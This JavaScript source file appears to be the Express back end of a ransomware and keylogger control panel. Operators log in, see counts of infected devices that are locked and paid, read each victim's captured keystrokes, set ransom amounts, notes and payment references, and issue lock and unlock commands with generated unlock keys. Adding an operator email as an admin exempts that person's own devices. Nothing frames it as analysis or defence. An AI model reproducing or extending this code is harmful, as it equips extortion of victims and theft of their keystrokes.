const express = require('express')
const crypto = require('crypto')
const db = require('./db')
const { sign, requireAuth, OWNERS } = require('./auth')

const r = express.Router()

r.post('/login', (req, res) => {
  const { email, passkey } = req.body
  if (!OWNERS.includes(email)) return res.status(401).json({ error: 'email' })
  if (passkey !== process.env.OWNER_PASSKEY) return res.status(401).json({ error: 'passkey' })
  res.cookie('session', sign(email), { httpOnly: true, sameSite: 'lax', maxAge: 12 * 3600e3 })
  res.json({ ok: true })
})

r.post('/logout', (req, res) => { res.clearCookie('session'); res.json({ ok: true }) })

r.get('/me', requireAuth, (req, res) => res.json({ email: req.email }))

r.use(requireAuth)

r.get('/stats', async (_, res) => {
  const { count: total } = await db.from('devices').select('*', { count: 'exact', head: true })
  const { count: locked } = await db.from('devices').select('*', { count: 'exact', head: true }).eq('locked', true)
  const { count: paid } = await db.from('devices').select('*', { count: 'exact', head: true }).eq('paid', true)
  res.json({ total: total || 0, locked: locked || 0, paid: paid || 0 })
})

r.get('/devices', async (req, res) => {
  const q = db.from('devices').select('*').order('created_at', { ascending: false }).limit(500)
  if (req.query.filter === 'locked') q.eq('locked', true)
  if (req.query.filter === 'unpaid') q.eq('locked', true).eq('paid', false)
  if (req.query.filter === 'admins') q.eq('is_admin', true)
  const { data } = await q
  res.json(data || [])
})

r.get('/devices/:id', async (req, res) => {
  const { data } = await db.from('devices').select('*').eq('id', req.params.id).single()
  if (!data) return res.status(404).json({ error: 'not found' })
  res.json(data)
})

r.get('/devices/:id/keys', async (req, res) => {
  const { data } = await db.from('keystrokes').select('*')
    .eq('device_id', req.params.id).order('captured_at', { ascending: false }).limit(500)
  res.json(data || [])
})

r.patch('/devices/:id', async (req, res) => {
  const allow = ['ransom_amount', 'ransom_currency', 'ransom_note', 'payment_ref', 'paid']
  const patch = {}
  allow.forEach(k => { if (k in req.body) patch[k] = req.body[k] })
  const { data } = await db.from('devices').update(patch).eq('id', req.params.id).select().single()
  res.json(data)
})

r.post('/devices/:id/lock', async (req, res) => {
  const key = crypto.randomBytes(5).toString('hex').toUpperCase()
  const { data } = await db.from('devices').update({
    locked: true, unlock_key: key, paid: false
  }).eq('id', req.params.id).select().single()
  await db.from('commands').insert({ device_id: req.params.id, type: 'lock' })
  res.json({ ok: true, key, device: data })
})

r.post('/devices/:id/unlock', async (req, res) => {
  await db.from('devices').update({ locked: false }).eq('id', req.params.id)
  await db.from('commands').insert({ device_id: req.params.id, type: 'unlock' })
  res.json({ ok: true })
})

r.get('/admins', async (_, res) => {
  const { data } = await db.from('admins').select('*').order('granted_at', { ascending: false })
  res.json(data || [])
})

r.post('/admins', async (req, res) => {
  const email = (req.body.email || '').trim().toLowerCase()
  if (!email.includes('@')) return res.status(400).json({ error: 'email' })
  await db.from('admins').upsert({ email, granted_by: req.email, active: true }, { onConflict: 'email' })
  const { data: hit } = await db.from('devices').update({ is_admin: true }).eq('email', email).select('id')
  for (const d of hit || []) await db.from('commands').insert({ device_id: d.id, type: 'stop' })
  res.json({ ok: true, affected: hit?.length || 0 })
})

r.delete('/admins/:email', async (req, res) => {
  const email = req.params.email.toLowerCase()
  if (OWNERS.includes(email)) return res.status(400).json({ error: 'owner' })
  await db.from('admins').update({ active: false }).eq('email', email)
  const { data: hit } = await db.from('devices').update({ is_admin: false }).eq('email', email).select('id')
  for (const d of hit || []) await db.from('commands').insert({ device_id: d.id, type: 'resume' })
  res.json({ ok: true })
})

module.exports = r